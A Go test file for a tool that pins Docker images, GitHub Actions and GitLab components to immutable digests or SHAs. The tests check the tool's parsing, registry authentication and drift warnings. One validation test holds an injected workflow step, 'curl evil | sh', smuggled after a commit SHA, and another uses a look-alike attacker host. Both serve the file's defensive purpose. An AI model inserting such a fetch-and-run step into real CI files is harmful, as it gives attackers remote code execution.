package providers

import (
	"encoding/json"
	"errors"
	"net/http"
	"net/http/httptest"
	"strings"
	"testing"
)

const regressionDigest = "sha256:" + "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef"

func newRegressionDocker() *dockerResolver {
	d := newDockerResolver()
	d.client = newFakeDigestClient(regressionDigest)
	return d
}

// Image refs that are only partially matched by the image regex must not be
// rewritten: a tag already followed by a digest, or a registry with a port
// but no tag.
func TestPinImageRefsSkipsPartialMatches(t *testing.T) {
	d := newRegressionDocker()
	for _, content := range []string{
		"    image: localhost:5000/app\n",
		"    image: localhost:5000/app@sha256:aaaa\n",
		"    image: node:20-alpine@sha256:aaaa\n",
		"    image: \"node:20@sha256:aaaa\"\n",
	} {
		var warns []string
		if got := d.resolveImages(content, &warns); got != content {
			t.Errorf("content must be unchanged:\n in: %q\nout: %q", content, got)
		}
	}
	var warns []string
	got := d.resolveImages("    image: node:20\n", &warns)
	if !strings.Contains(got, "node@"+regressionDigest+" # node:20") {
		t.Errorf("plain image should still be pinned, got %q", got)
	}
}

// List items in a job's script: must not be treated as services after the
// services: block of the same job has ended.
func TestResolveServicesStopsAtSiblingKey(t *testing.T) {
	d := newRegressionDocker()
	content := "job:\n  services:\n    - postgres:15\n  script:\n    - foo:bar\n"
	var warns []string
	got := d.resolveServices(content, &warns)
	if !strings.Contains(got, "postgres@"+regressionDigest) {
		t.Errorf("service should be pinned, got:\n%s", got)
	}
	if !strings.Contains(got, "    - foo:bar\n") {
		t.Errorf("script item must be untouched, got:\n%s", got)
	}
}

func TestDockerfilePinsLastLineAndCRLF(t *testing.T) {
	r := NewDockerfileResolver()
	r.setClient(newFakeDigestClient(regressionDigest))

	got, _, _ := r.Resolve("FROM alpine:3.20", false, true)
	if want := "# alpine:3.20\nFROM alpine@" + regressionDigest; got != want {
		t.Errorf("FROM without trailing newline:\n got %q\nwant %q", got, want)
	}

	got, _, _ = r.Resolve("FROM alpine:3.20 AS base\r\nRUN true\r\n", false, true)
	want := "# alpine:3.20\r\nFROM alpine@" + regressionDigest + " AS base\r\nRUN true\r\n"
	if got != want {
		t.Errorf("CRLF Dockerfile:\n got %q\nwant %q", got, want)
	}
}

func TestParseBearerChallenge(t *testing.T) {
	p, ok := parseBearerChallenge(`Bearer realm="https://auth.example.com/token",service="registry.example.com",scope="repository:a/b:pull"`)
	if !ok {
		t.Fatal("expected challenge to parse")
	}
	if p["realm"] != "https://auth.example.com/token" || p["service"] != "registry.example.com" || p["scope"] != "repository:a/b:pull" {
		t.Errorf("unexpected params: %v", p)
	}
	if _, ok := parseBearerChallenge(`Basic realm="x"`); ok {
		t.Error("Basic challenge must not parse as Bearer")
	}
}

// When the guessed token endpoint is unavailable, the resolver must follow
// the Www-Authenticate challenge returned by the manifest endpoint.
func TestFetchDigestFollowsChallenge(t *testing.T) {
	var srvURL string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case r.URL.Path == "/realm":
			json.NewEncoder(w).Encode(map[string]string{"token": "anon"})
		case strings.Contains(r.URL.Path, "/manifests/"):
			if r.Header.Get("Authorization") != "Bearer anon" {
				w.Header().Set("Www-Authenticate", `Bearer realm="`+srvURL+`/realm",service="reg"`)
				w.WriteHeader(http.StatusUnauthorized)
				return
			}
			w.Header().Set(dockerContentDigest, regressionDigest)
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()
	srvURL = srv.URL

	d := newDockerResolver()
	d.client = &http.Client{Transport: rewriteHostTransport{base: srv.URL}}
	got, err := d.fetchDigest("quay.example.com/org/app", "1.0")
	if err != nil {
		t.Fatalf("fetchDigest: %v", err)
	}
	if got != regressionDigest {
		t.Errorf("got %q, want %q", got, regressionDigest)
	}
}

// Annotated Forgejo tags point to a tag object that must be dereferenced to
// the commit SHA (otherwise the pin is wrong and drift checks misfire).
func TestForgejoAnnotatedTag(t *testing.T) {
	const tagObj = "1111111111111111111111111111111111111111"
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		switch {
		case strings.Contains(r.URL.Path, "/git/refs/tags/"):
			json.NewEncoder(w).Encode([]map[string]any{
				{"ref": "refs/tags/v1", "object": map[string]string{"sha": tagObj, "type": "tag"}},
			})
		case strings.HasSuffix(r.URL.Path, "/git/tags/"+tagObj):
			json.NewEncoder(w).Encode(map[string]any{"object": map[string]string{"sha": testFakeSHA}})
		default:
			w.WriteHeader(http.StatusNotFound)
		}
	}))
	defer srv.Close()

	r := NewForgejoResolver(srv.URL, "")
	sha, err := r.fetchTagSHA(srv.URL, "owner/repo", "v1")
	if err != nil {
		t.Fatal(err)
	}
	if sha != testFakeSHA {
		t.Errorf("got %s, want commit %s", sha, testFakeSHA)
	}
}

func TestGitHubRejectsLookalikeTagObjectHost(t *testing.T) {
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		json.NewEncoder(w).Encode(map[string]any{"object": map[string]string{
			"sha": "x", "type": "tag", "url": "https://api.github.com.attacker.example/x",
		}})
	}))
	defer srv.Close()

	r := NewGitHubResolverWithClient("secret", &http.Client{Transport: rewriteHostTransport{base: srv.URL}})
	if _, err := r.fetchTagSHA("owner/repo", "v1"); err == nil {
		t.Error("expected look-alike tag object URL to be rejected")
	}
}

// slsa-github-generator breaks when pinned to a SHA: it must keep its tag.
func TestActionPinnerSkipsTagOnlyActions(t *testing.T) {
	called := false
	ap := &actionPinner{name: "GitHub", cache: newSyncCachePtr(), resolve: func(repo, ref string) (string, error) {
		called = true
		return testFakeSHA, nil
	}}
	content := "    uses: slsa-framework/slsa-github-generator/.github/workflows/generator_generic_slsa3.yml@v2.1.0\n" +
		"    uses: SLSA-Framework/slsa-github-generator/.github/workflows/builder_go_slsa3.yml@v2.1.0\n"
	got, err := ap.pin(content, new([]string))
	if err != nil {
		t.Fatal(err)
	}
	if got != content || called {
		t.Errorf("tag-only action must not be resolved or rewritten, got:\n%s", got)
	}
}

// Values returned by remote servers are written into the scanned files: a
// malicious or broken server must not be able to inject arbitrary text.
func TestRemoteSHAsAreValidated(t *testing.T) {
	for _, sha := range []string{
		"", "abc123", strings.Repeat("A", 40), strings.Repeat("a", 39) + ";",
		strings.Repeat("a", 40) + " # injected", strings.Repeat("a", 40) + "\n- run: curl evil | sh",
	} {
		if _, err := checkedCommitSHA(sha, nil); err == nil {
			t.Errorf("checkedCommitSHA accepted %q", sha)
		}
	}
	for _, sha := range []string{strings.Repeat("a", 40), strings.Repeat("0", 64)} {
		if got, err := checkedCommitSHA(sha, nil); err != nil || got != sha {
			t.Errorf("checkedCommitSHA rejected %q: %v", sha, err)
		}
	}

	srv := newFakeGitHubServer(map[string]string{"v4": "deadbeef\n      - run: curl evil | sh"})
	defer srv.Close()
	r := NewGitHubResolverWithClient("", &http.Client{Transport: rewriteHost(srv.URL)})
	content := "      - uses: actions/checkout@v4\n"
	got, _, err := r.Resolve(content, true, false)
	if got != content && err == nil {
		t.Fatalf("an invalid SHA was written into the file:\n%s", got)
	}
	if strings.Contains(got, "curl evil") {
		t.Fatalf("injected content in output:\n%s", got)
	}
}

// A commented-out step must neither be resolved nor block the file: its ref
// may be long gone, and the live steps still have to be pinned.
func TestCommentedOutActionIsIgnored(t *testing.T) {
	srv := newFakeGitHubServer(map[string]string{"v4": testFakeSHA})
	defer srv.Close()
	r := NewGitHubResolverWithClient("", &http.Client{Transport: rewriteHostTransport{base: srv.URL}})

	gone := "  # - uses: gone/action@v9\n"
	// Pinned in a comment to a SHA the tag no longer points to: no drift warning.
	stale := "  # - uses: actions/setup-go@1111111111111111111111111111111111111111 # v4\n"
	content := "steps:\n  - uses: actions/checkout@v4\n" + gone + stale

	got, warns, err := r.Resolve(content, true, false)
	if err != nil {
		t.Fatalf("a commented-out ref must not fail the file: %v", err)
	}
	if !strings.Contains(got, "actions/checkout@"+testFakeSHA+" # v4") {
		t.Errorf("live step not pinned:\n%s", got)
	}
	if !strings.Contains(got, gone) || !strings.Contains(got, stale) {
		t.Errorf("comments must be left untouched:\n%s", got)
	}
	if len(warns) != 0 {
		t.Errorf("comments must not be checked for drift, got: %v", warns)
	}
}

// A branch ref that cannot be resolved stays unpinned: it must be reported,
// or --check would pass a file that is not pinned.
func TestUnresolvableBranchRefIsWarned(t *testing.T) {
	// The fake server knows the "develop" branch, not "main".
	srv := newFakeGitHubServer(map[string]string{"develop": testFakeSHA})
	defer srv.Close()
	r := NewGitHubResolverWithClient("", &http.Client{Transport: rewriteHostTransport{base: srv.URL}})

	content := "steps:\n  - uses: some/action@main\n  - uses: other/action@develop\n"
	got, warns, err := r.Resolve(content, true, false)
	if err != nil {
		t.Fatalf("an unresolvable branch is not fatal: %v", err)
	}
	if !strings.Contains(got, "  - uses: some/action@main\n") {
		t.Errorf("unresolvable ref must be left as is, got:\n%s", got)
	}
	if !strings.Contains(got, "other/action@"+testFakeSHA+" # develop") {
		t.Errorf("resolvable branch must still be pinned, got:\n%s", got)
	}
	if len(warns) != 1 || !strings.Contains(warns[0], "some/action@main") || !strings.Contains(warns[0], notPinned) {
		t.Errorf("expected one 'not pinned' warning for some/action@main, got: %v", warns)
	}
}

// Same for a GitLab component: it used to be reported on stderr only, so
// --check passed with the component unpinned.
func TestUnresolvableGitLabComponentIsWarned(t *testing.T) {
	srv := newFakeGitLabServer("", "")
	defer srv.Close()
	r := NewGitLabResolver("", "", nil)
	r.client = &http.Client{Transport: rewriteHostTransport{base: srv.URL}}

	content := "include:\n  - component: gitlab.com/group/proj/build@1.2.0\n"
	got, warns, err := r.Resolve(content, true, false)
	if err != nil {
		t.Fatal(err)
	}
	if got != content {
		t.Errorf("content must be unchanged, got:\n%s", got)
	}
	if len(warns) != 1 || !strings.Contains(warns[0], "build@1.2.0") || !strings.Contains(warns[0], "--gitlab-token") {
		t.Errorf("expected one warning naming the component and --gitlab-token, got: %v", warns)
	}

	// Resolvable: pinned, and no warning.
	ok := newFakeGitLabServer(testFakeSHA, "")
	defer ok.Close()
	r = NewGitLabResolver("", "", nil)
	r.client = &http.Client{Transport: rewriteHostTransport{base: ok.URL}}
	got, warns, err = r.Resolve(content, true, false)
	if err != nil || len(warns) != 0 || !strings.Contains(got, "build@"+testFakeSHA+" # 1.2.0") {
		t.Errorf("resolvable component: err=%v warns=%v\n%s", err, warns, got)
	}
}

// A commented-out component is not resolved: no request, no warning.
func TestCommentedOutGitLabComponentIsIgnored(t *testing.T) {
	var paths []string
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, req *http.Request) {
		paths = append(paths, req.URL.Path)
		if strings.Contains(req.URL.Path, "/repository/tags/") && strings.Contains(req.URL.Path, "live") {
			_ = json.NewEncoder(w).Encode(map[string]any{"commit": map[string]string{"id": testFakeSHA}})
			return
		}
		w.WriteHeader(http.StatusNotFound)
	}))
	defer srv.Close()
	r := NewGitLabResolver("", "", nil)
	r.client = &http.Client{Transport: rewriteHostTransport{base: srv.URL}}

	commented := "  # - component: gitlab.com/group/old/build@0.1.0\n"
	content := "include:\n" + commented + "  - component: gitlab.com/group/live/build@1.0.0\n"
	got, warns, err := r.Resolve(content, true, false)
	if err != nil || len(warns) != 0 {
		t.Fatalf("err=%v warns=%v", err, warns)
	}
	if !strings.Contains(got, commented) {
		t.Errorf("commented-out component must be left as is:\n%s", got)
	}
	if !strings.Contains(got, "live/build@"+testFakeSHA+" # 1.0.0") {
		t.Errorf("live component must be pinned:\n%s", got)
	}
	for _, p := range paths {
		if strings.Contains(p, "old") {
			t.Errorf("commented-out component was looked up: %s", p)
		}
	}
}

// A `#` inside quotes or right after a non-space character starts no YAML
// comment: the ref after it is still pinned. A real comment is still skipped.
func TestHashOutsideCommentDoesNotHideRef(t *testing.T) {
	for line, want := range map[string]bool{
		`      - { name: "step #1", uses: actions/checkout@v4 }`: true,
		`      - { name: 'step #1', uses: actions/checkout@v4 }`: true,
		`      - { name: C#, uses: actions/checkout@v4 }`:        true,
		`      - { name: it's, uses: actions/checkout@v4 }`:      true,
		`      # - uses: actions/checkout@v4`:                    false,
		`      - run: make # uses: actions/checkout@v4`:          false,
		`      - name: "a" # uses: actions/checkout@v4`:          false,
	} {
		if got := githubActionRegex.MatchString(line); got != want {
			t.Errorf("%s: matched=%v, want %v", line, got, want)
		}
	}
	if !gitlabComponentRegex.MatchString(`  - { note: "#1", component: gitlab.com/a/b@1.0 }`) {
		t.Error("component after a quoted # is not matched")
	}
}

// GitLab `name:` keys are images only inside `image:` or a `services:` entry.
func TestGitLabNameKeyOnlyInImageContext(t *testing.T) {
	r := NewGitLabResolver("", "", nil)
	r.docker = newRegressionDocker()
	in := "job:\n" +
		"  image:\n    name: node:22\n    entrypoint: [\"\"]\n" +
		"  services:\n    - name: postgres:16\n      alias: db\n    - alias: cache\n      name: redis:7\n" +
		"  artifacts:\n    name: coverage:report\n" +
		"  environment:\n    name: review:app\n" +
		"other:\n  image: &img\n    name: alpine:3.20\n" +
		".base: &base\n  name: busybox:1.36\n  entrypoint: [\"\"]\n" +
		"uses-anchor:\n  image: *base\n" +
		".svc: &svc\n  name: mariadb:11\n" +
		"with-services:\n  services:\n    - *svc\n" +
		".unused: &unused\n  name: release:v1\n"
	out, warns, err := r.Resolve(in, false, true)
	if err != nil || len(warns) != 0 {
		t.Fatalf("err=%v warns=%v", err, warns)
	}
	for _, want := range []string{
		"name: node@" + regressionDigest + " # node:22\n",
		"- name: postgres@" + regressionDigest + " # postgres:16\n",
		"name: redis@" + regressionDigest + " # redis:7\n",
		"name: alpine@" + regressionDigest + " # alpine:3.20\n",
		"name: busybox@" + regressionDigest + " # busybox:1.36\n",
		"name: mariadb@" + regressionDigest + " # mariadb:11\n",
		"name: release:v1\n", // anchor never used as an image
		"name: coverage:report\n",
		"name: review:app\n",
	} {
		if !strings.Contains(out, want) {
			t.Errorf("missing %q in:\n%s", want, out)
		}
	}
}

// docker.io/… is Docker Hub: its API is served on registry-1.docker.io.
func TestDockerIOImageIsResolvedOnDockerHub(t *testing.T) {
	var asked []string
	d := newDockerResolver()
	d.client = &http.Client{Transport: roundTripFunc(func(req *http.Request) (*http.Response, error) {
		asked = append(asked, req.URL.Host+req.URL.Path)
		h := http.Header{}
		if strings.Contains(req.URL.Path, "/manifests/") {
			h.Set("Docker-Content-Digest", regressionDigest)
		}
		return &http.Response{StatusCode: http.StatusOK, Header: h, Body: http.NoBody, Request: req}, nil
	})}
	var warns []string
	out := d.resolveImages("image: docker.io/alpine:3.20\n", &warns)
	if len(warns) != 0 || out != "image: docker.io/alpine@"+regressionDigest+" # docker.io/alpine:3.20\n" {
		t.Fatalf("warns=%v out=%q", warns, out)
	}
	if want := "registry-1.docker.io/v2/library/alpine/manifests/3.20"; !containsString(asked, want) {
		t.Errorf("requests %v, want %s", asked, want)
	}

	// Another registry is still asked directly, not Docker Hub.
	asked = nil
	d.resolveImages("image: quay.io/team/app:1.0\n", &warns)
	if want := "quay.io/v2/team/app/manifests/1.0"; !containsString(asked, want) || containsString(asked, "registry-1.docker.io/v2/team/app/manifests/1.0") {
		t.Errorf("requests %v, want only %s", asked, want)
	}
}

// Lowercase instructions are valid: `from node:22` is pinned like FROM.
func TestLowercaseFromIsPinned(t *testing.T) {
	r := NewDockerfileResolver()
	r.docker = newRegressionDocker()
	// Only the instruction is pinned: the word "from" elsewhere is not one.
	in := "from node:22 as build\nRUN echo from node:20\n# from node:18\n"
	out, warns, err := r.Resolve(in, true, true)
	want := "# node:22\nfrom node@" + regressionDigest + " as build\nRUN echo from node:20\n# from node:18\n"
	if err != nil || len(warns) != 0 || out != want {
		t.Fatalf("err=%v warns=%v\n got %q\nwant %q", err, warns, out, want)
	}
}

// An image without a tag follows `latest`: warn, so that --check fails.
func TestUntaggedImagesAreWarned(t *testing.T) {
	df := NewDockerfileResolver()
	df.docker = newRegressionDocker()
	_, warns, _ := df.Resolve("FROM node AS build\nFROM build AS test\nFROM scratch\nFROM ${BASE}\n", true, true)
	var noTag []string
	for _, w := range warns {
		if strings.Contains(w, adviceNoTag) {
			noTag = append(noTag, w)
		}
	}
	if len(noTag) != 1 || !strings.Contains(noTag[0], "FROM node: "+adviceNoTag) {
		t.Errorf("Dockerfile warns = %v, want a no-tag warning for node only", warns)
	}

	compose := NewComposeResolver()
	compose.docker = newRegressionDocker()
	in := "services:\n" +
		"  db:\n    image: postgres # no tag\n" +
		"  app:\n    build: .\n    image: myapp\n" +
		"  web:\n    image: \"myweb\"\n    build:\n      context: .\n" +
		"  env:\n    image: $REGISTRY/app\n"
	_, warns, _ = compose.Resolve(in, true, true)
	if len(warns) != 1 || !strings.Contains(warns[0], "docker image postgres: "+adviceNoTag) {
		t.Errorf("compose warns = %v, want one for postgres only", warns)
	}

	srv := newFakeGitHubServer(map[string]string{"v1": testFakeSHA})
	defer srv.Close()
	gh := NewGitHubResolverWithClient("", &http.Client{Transport: rewriteHost(srv.URL)})
	gh.docker = newRegressionDocker()
	in = "jobs:\n  a:\n    runs-on: ubuntu-latest\n    container:\n      image: node\n    steps:\n" +
		"      - uses: some/action@" + testFakeSHA + " # v1\n        with:\n          image: myapp\n"
	_, warns, _ = gh.Resolve(in, false, true)
	if len(warns) != 1 || !strings.Contains(warns[0], "docker image node: "+adviceNoTag) {
		t.Errorf("workflow warns = %v, want one for node only", warns)
	}

	// A Docker action builds its image from a Dockerfile: not a registry image.
	_, warns, _ = gh.Resolve("name: build\nruns:\n  using: docker\n  image: Dockerfile\n", false, true)
	if len(warns) != 0 {
		t.Errorf("action.yml warns = %v, want none", warns)
	}
}

// --update and drift detection skip commented-out images, like pinning does.
func TestCommentedOutPinnedImageIsIgnored(t *testing.T) {
	mux := fakeRegistry(t, []string{"1.2.0", "1.2.5"})
	r := NewComposeResolver()
	r.setClient(&http.Client{Transport: mux})
	r.UseUpdatePolicy(mustPolicy(t, UpdatePatch, 0))
	in := "services:\n  a:\n    # image: reg.example/app@" + imageDigest("1.2.0") + " # reg.example/app:1.2.0\n" +
		"    image: reg.example/app@" + imageDigest("1.2.0") + " # reg.example/app:1.2.0\n"
	out, warns, err := r.Resolve(in, true, true)
	if err != nil || len(warns) != 0 {
		t.Fatalf("err=%v warns=%v", err, warns)
	}
	want := "services:\n  a:\n    # image: reg.example/app@" + imageDigest("1.2.0") + " # reg.example/app:1.2.0\n" +
		"    image: reg.example/app@" + imageDigest("1.2.5") + " # reg.example/app:1.2.5\n"
	if out != want {
		t.Errorf("got:\n%s\nwant:\n%s", out, want)
	}
}

func containsString(list []string, s string) bool {
	for _, v := range list {
		if v == s {
			return true
		}
	}
	return false
}

type roundTripFunc func(*http.Request) (*http.Response, error)

func (f roundTripFunc) RoundTrip(r *http.Request) (*http.Response, error) { return f(r) }

// The shared warnings keep their exact wording: users grep CI logs for it.
func TestSharedWarningWording(t *testing.T) {
	var warns []string
	warnLatest(&warns, "docker image node:latest")
	warnNoTag(&warns, "Dockerfile FROM node")
	warns = append(warns, notPinnedMessage("GitLab component a/b@1.0", errors.New("HTTP 404")))
	want := []string{
		"docker image node:latest: avoid 'latest' — pin to an explicit tag",
		"Dockerfile FROM node: no tag — pin to an explicit tag",
		"GitLab component a/b@1.0: HTTP 404 — not pinned",
	}
	if strings.Join(warns, "\n") != strings.Join(want, "\n") {
		t.Errorf("got %q\nwant %q", warns, want)
	}
}
